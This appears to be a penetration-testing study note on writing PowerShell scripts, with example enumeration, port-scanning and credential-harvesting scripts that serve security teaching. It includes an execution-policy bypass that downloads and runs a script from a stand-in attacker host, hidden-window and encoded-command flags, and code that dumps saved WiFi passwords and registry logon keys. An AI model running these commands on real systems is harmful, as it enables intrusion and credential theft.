# PowerShell Scripts

> **Creating Custom Tools and Automation for Penetration Testing**

## 🎯 Overview

PowerShell scripts (`.ps1` files) are collections of PowerShell commands, functions, and logic that can be executed as standalone programs. For penetration testers, scripts provide a way to automate tasks, create custom tools, and package complex operations into reusable components.

## 📜 Script Fundamentals

### What are PowerShell Scripts?
- **Extension**: `.ps1` files (PowerShell Script)
- **Content**: PowerShell commands, functions, variables, and logic
- **Execution**: Run from PowerShell console or command line
- **Scope**: Can accept parameters and return values
- **Purpose**: Automate tasks and create custom tools

### Script Structure
```powershell
# Script header with metadata
<#
.SYNOPSIS
    Brief description of script purpose
.DESCRIPTION
    Detailed description of what the script does
.PARAMETER ParameterName
    Description of parameters
.EXAMPLE
    Example usage
.NOTES
    Additional information
#>

# Parameters section
param(
    [Parameter(Mandatory=$true)]
    [string]$Target,
    
    [int[]]$Ports = @(80, 443, 445)
)

# Main script logic
Write-Host "Starting scan of $Target"
# Script functionality here
```

## ⚙️ Script Execution

### Basic Execution
```powershell
# Execute script in current directory
.\script.ps1

# Execute with parameters
.\script.ps1 -Target "192.168.1.100" -Ports 80,443,445

# Execute from full path
C:\Tools\myscript.ps1
```

### Command Line Execution
```cmd
# Execute via cmd.exe
powershell.exe -ExecutionPolicy Bypass -File ".\script.ps1"

# Execute with hidden window
powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File ".\script.ps1"

# Execute encoded script
powershell.exe -EncodedCommand <base64_encoded_script>
```

### Execution Policy Bypass
```powershell
# Bypass for current session
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process

# Bypass via command line
powershell.exe -ExecutionPolicy Bypass .\script.ps1

# Bypass via download and execute
IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/script.ps1')
```

## 🛠️ Essential Script Components

### 1. **Parameters and Input Validation**
```powershell
param(
    [Parameter(Mandatory=$true, HelpMessage="Target IP or hostname")]
    [ValidateNotNullOrEmpty()]
    [string]$Target,
    
    [Parameter(Mandatory=$false)]
    [ValidateRange(1,65535)]
    [int[]]$Ports = @(80, 443, 445),
    
    [Parameter(Mandatory=$false)]
    [ValidateSet("TCP", "UDP")]
    [string]$Protocol = "TCP",
    
    [switch]$Verbose
)
```

### 2. **Functions and Logic**
```powershell
function Test-PortConnectivity {
    param($Target, $Port, $Protocol)
    
    try {
        if ($Protocol -eq "TCP") {
            $socket = New-Object System.Net.Sockets.TcpClient($Target, $Port)
            $socket.Close()
            return $true
        }
    } catch {
        return $false
    }
}

# Main logic
foreach ($port in $Ports) {
    if (Test-PortConnectivity -Target $Target -Port $port -Protocol $Protocol) {
        Write-Host "$Target`:$port is open" -ForegroundColor Green
    }
}
```

### 3. **Error Handling**
```powershell
try {
    # Risky operation
    $result = Get-WmiObject -Class Win32_OperatingSystem -ComputerName $Target
    Write-Host "Success: $($result.Caption)"
} catch [System.Management.ManagementException] {
    Write-Warning "WMI access denied or target unreachable"
} catch {
    Write-Error "Unexpected error: $($_.Exception.Message)"
} finally {
    # Cleanup code
    Write-Host "Operation completed"
}
```

## 🎯 Common Penetration Testing Scripts

### 1. **System Enumeration Script**
```powershell
<#
.SYNOPSIS
    Comprehensive system enumeration for penetration testing
#>

param(
    [string]$Target = $env:COMPUTERNAME,
    [switch]$Detailed
)

function Get-SystemInfo {
    param($ComputerName)
    
    try {
        $os = Get-WmiObject -Class Win32_OperatingSystem -ComputerName $ComputerName
        $computer = Get-WmiObject -Class Win32_ComputerSystem -ComputerName $ComputerName
        $bios = Get-WmiObject -Class Win32_BIOS -ComputerName $ComputerName
        
        [PSCustomObject]@{
            ComputerName = $computer.Name
            OS = $os.Caption
            Version = $os.Version
            Architecture = $os.OSArchitecture
            Domain = $computer.Domain
            Manufacturer = $computer.Manufacturer
            Model = $computer.Model
            TotalMemory = [math]::Round($computer.TotalPhysicalMemory/1GB, 2)
            SerialNumber = $bios.SerialNumber
            LastBoot = $os.ConvertToDateTime($os.LastBootUpTime)
        }
    } catch {
        Write-Error "Failed to enumerate $ComputerName`: $($_.Exception.Message)"
    }
}

function Get-NetworkInfo {
    param($ComputerName)
    
    try {
        $adapters = Get-WmiObject -Class Win32_NetworkAdapterConfiguration -ComputerName $ComputerName | 
                   Where-Object {$_.IPEnabled -eq $true}
        
        foreach ($adapter in $adapters) {
            [PSCustomObject]@{
                Description = $adapter.Description
                IPAddress = $adapter.IPAddress -join ", "
                SubnetMask = $adapter.IPSubnet -join ", "
                DefaultGateway = $adapter.DefaultIPGateway -join ", "
                DNSServers = $adapter.DNSServerSearchOrder -join ", "
                MACAddress = $adapter.MACAddress
            }
        }
    } catch {
        Write-Error "Failed to get network info: $($_.Exception.Message)"
    }
}

# Main execution
Write-Host "=== System Enumeration for $Target ===" -ForegroundColor Cyan

$systemInfo = Get-SystemInfo -ComputerName $Target
$systemInfo | Format-List

if ($Detailed) {
    Write-Host "`n=== Network Configuration ===" -ForegroundColor Cyan
    Get-NetworkInfo -ComputerName $Target | Format-Table -AutoSize
    
    Write-Host "`n=== Running Processes ===" -ForegroundColor Cyan
    Get-WmiObject -Class Win32_Process -ComputerName $Target | 
        Select-Object Name, ProcessId, CommandLine | 
        Sort-Object Name | Format-Table -AutoSize
}
```

### 2. **Network Discovery Script**
```powershell
<#
.SYNOPSIS
    Network discovery and port scanning tool
#>

param(
    [Parameter(Mandatory=$true)]
    [string]$Network,
    
    [int[]]$Ports = @(21,22,23,25,53,80,110,135,139,143,443,445,993,995,1723,3306,3389,5432,5900,8080),
    
    [int]$Timeout = 1000,
    
    [switch]$PingOnly
)

function Test-HostAlive {
    param($IPAddress)
    
    try {
        $ping = New-Object System.Net.NetworkInformation.Ping
        $result = $ping.Send($IPAddress, $Timeout)
        return $result.Status -eq "Success"
    } catch {
        return $false
    }
}

function Test-Port {
    param($IPAddress, $Port, $Timeout)
    
    try {
        $tcpClient = New-Object System.Net.Sockets.TcpClient
        $asyncResult = $tcpClient.BeginConnect($IPAddress, $Port, $null, $null)
        $wait = $asyncResult.AsyncWaitHandle.WaitOne($Timeout, $false)
        
        if ($wait) {
            try {
                $tcpClient.EndConnect($asyncResult)
                $tcpClient.Close()
                return $true
            } catch {
                return $false
            }
        } else {
            return $false
        }
    } catch {
        return $false
    }
}

# Validate network format
if ($Network -notmatch '^\d{1,3}\.\d{1,3}\.\d{1,3}$') {
    Write-Error "Invalid network format. Use format: 192.168.1"
    exit 1
}

Write-Host "Starting network discovery on $Network.0/24" -ForegroundColor Green

$aliveHosts = @()

# Host discovery
Write-Host "Discovering live hosts..." -ForegroundColor Yellow
for ($i = 1; $i -le 254; $i++) {
    $ip = "$Network.$i"
    if (Test-HostAlive -IPAddress $ip) {
        Write-Host "$ip is alive" -ForegroundColor Green
        $aliveHosts += $ip
    }
}

if ($aliveHosts.Count -eq 0) {
    Write-Host "No live hosts found" -ForegroundColor Red
    exit
}

if (-not $PingOnly) {
    # Port scanning
    Write-Host "`nScanning ports on live hosts..." -ForegroundColor Yellow
    
    foreach ($host in $aliveHosts) {
        Write-Host "`nScanning $host..." -ForegroundColor Cyan
        
        foreach ($port in $Ports) {
            if (Test-Port -IPAddress $host -Port $port -Timeout $Timeout) {
                Write-Host "  $host`:$port - OPEN" -ForegroundColor Green
            }
        }
    }
}

Write-Host "`nScan completed. Found $($aliveHosts.Count) live hosts." -ForegroundColor Green
```

### 3. **Credential Harvesting Script**
```powershell
<#
.SYNOPSIS
    Harvest credentials from various sources
.NOTES
    For authorized penetration testing only
#>

param(
    [string]$OutputPath = ".\credentials.txt",
    [switch]$IncludeRegistry,
    [switch]$IncludeBrowsers
)

function Get-RegistryCredentials {
    $credPaths = @(
        "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Internet Settings"
    )
    
    foreach ($path in $credPaths) {
        try {
            $keys = Get-ItemProperty -Path $path -ErrorAction SilentlyContinue
            if ($keys) {
                Write-Host "Found registry keys in $path" -ForegroundColor Yellow
                $keys | Format-List
            }
        } catch {
            # Silently continue
        }
    }
}

function Get-SavedWiFiPasswords {
    try {
        $profiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object {
            $_.ToString().Split(":")[1].Trim()
        }
        
        foreach ($profile in $profiles) {
            $details = netsh wlan show profile name="$profile" key=clear
            $password = $details | Select-String "Key Content" | ForEach-Object {
                $_.ToString().Split(":")[1].Trim()
            }
            
            if ($password) {
                Write-Host "WiFi Profile: $profile - Password: $password" -ForegroundColor Green
            }
        }
    } catch {
        Write-Warning "Failed to extract WiFi passwords"
    }
}

function Get-BrowserPasswords {
    # Chrome passwords (requires additional tools for decryption)
    $chromePath = "$env:USERPROFILE\AppData\Local\Google\Chrome\User Data\Default\Login Data"
    if (Test-Path $chromePath) {
        Write-Host "Found Chrome password database: $chromePath" -ForegroundColor Yellow
    }
    
    # Firefox passwords
    $firefoxPath = "$env:USERPROFILE\AppData\Roaming\Mozilla\Firefox\Profiles"
    if (Test-Path $firefoxPath) {
        Write-Host "Found Firefox profiles: $firefoxPath" -ForegroundColor Yellow
    }
}

# Main execution
Write-Host "=== Credential Harvesting Started ===" -ForegroundColor Cyan

# WiFi passwords
Write-Host "`n=== WiFi Passwords ===" -ForegroundColor Yellow
Get-SavedWiFiPasswords

if ($IncludeRegistry) {
    Write-Host "`n=== Registry Credentials ===" -ForegroundColor Yellow
    Get-RegistryCredentials
}

if ($IncludeBrowsers) {
    Write-Host "`n=== Browser Credential Stores ===" -ForegroundColor Yellow
    Get-BrowserPasswords
}

Write-Host "`n=== Credential Harvesting Completed ===" -ForegroundColor Cyan
```

## 🔧 Advanced Script Techniques

### 1. **Logging and Output**
```powershell
function Write-Log {
    param(
        [string]$Message,
        [ValidateSet("INFO", "WARNING", "ERROR")]
        [string]$Level = "INFO",
        [string]$LogFile = ".\script.log"
    )
    
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $logEntry = "[$timestamp] [$Level] $Message"
    
    Write-Host $logEntry -ForegroundColor $(
        switch ($Level) {
            "INFO" { "White" }
            "WARNING" { "Yellow" }
            "ERROR" { "Red" }
        }
    )
    
    Add-Content -Path $LogFile -Value $logEntry
}

# Usage
Write-Log -Message "Script started" -Level "INFO"
Write-Log -Message "Warning message" -Level "WARNING"
Write-Log -Message "Error occurred" -Level "ERROR"
```

### 2. **Progress Tracking**
```powershell
$targets = @("192.168.1.1", "192.168.1.2", "192.168.1.3")
$total = $targets.Count
$current = 0

foreach ($target in $targets) {
    $current++
    $percent = [math]::Round(($current / $total) * 100)
    
    Write-Progress -Activity "Scanning targets" -Status "Processing $target" -PercentComplete $percent
    
    # Do work here
    Start-Sleep 2
}

Write-Progress -Activity "Scanning targets" -Completed
```

### 3. **Configuration Files**
```powershell
# Load configuration from JSON
$configPath = ".\config.json"
if (Test-Path $configPath) {
    $config = Get-Content $configPath | ConvertFrom-Json
} else {
    # Default configuration
    $config = @{
        Timeout = 5000
        Ports = @(80, 443, 445)
        LogLevel = "INFO"
    }
}

# Use configuration
$timeout = $config.Timeout
$ports = $config.Ports
```

## 🔗 Related Topics

- **[[PowerShell CLI Usage]]** - Executing scripts from command line
- **[[PowerShell Functions]]** - Building reusable code blocks
- **[[PowerShell Modules]]** - Packaging scripts for distribution
- **[[PowerShell Execution Policy]]** - Managing script execution restrictions
- **[[PowerShell Obfuscation]]** - Hiding script content

## 🏷️ Tags

#powershell #scripts #automation #pentesting #tools #custom-development

---

**Previous**: [[PowerShell Modules]]  
**Next**: [[PowerShell Execution Policy]]
